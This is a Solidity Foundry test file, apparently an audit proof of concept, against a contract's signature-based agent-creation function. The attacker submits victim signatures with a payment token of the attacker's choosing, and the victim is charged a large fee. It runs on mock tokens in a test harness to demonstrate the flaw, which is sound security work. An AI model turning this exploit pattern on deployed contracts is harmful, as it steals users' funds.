// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_205_L10_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);

        MockERC20 token2 = new MockERC20();

        blueprint.addPaymentAddress(address(mockToken));
        blueprint.addPaymentAddress(address(token2));
        blueprint.setCreateAgentTokenCost(address(mockToken), 1);
        blueprint.setCreateAgentTokenCost(address(token2), 100e18);

        uint256 pk = 0xA11CE;
        address victim = vm.addr(pk);
        address attacker = address(0xA77AC);

        mockToken.mint(victim, 1000e18);
        token2.mint(victim, 1000e18);

        vm.startPrank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);
        token2.approve(address(blueprint), type(uint256).max);
        vm.stopPrank();

        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));
        _measureToken(address(token2));

        bytes32 pid = keccak256("same-project");
        string memory prop = "proposal";
        string memory url1 = "url1";
        string memory url2 = "url2";

        bytes memory sig1 = _sign(pk, pid, prop, url1);
        bytes memory sig2 = _sign(pk, pid, prop, url2);

        vm.prank(attacker);
        bytes32 req1 = blueprint.createAgentWithTokenWithSig(
            pid, prop, address(0), url1, address(mockToken), sig1
        );

        vm.prank(attacker);
        bytes32 req2 = blueprint.createAgentWithTokenWithSig(
            pid, prop, address(0), url2, address(token2), sig2
        );

        assertTrue(req1 != bytes32(0) && req2 != bytes32(0), "both creates must succeed");
        assertEq(mockToken.balanceOf(victim), 1000e18 - 1, "dust fee collected");
        assertEq(token2.balanceOf(victim), 1000e18 - 100e18, "large fee collected");
    }

    function _sign(uint256 pk, bytes32 pid, string memory prop, string memory url)
        private
        view
        returns (bytes memory)
    {
        bytes32 digest = blueprint.getRequestDeploymentDigest(pid, prop, url);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(pk, digest);
        return abi.encodePacked(r, s, v);
    }
}
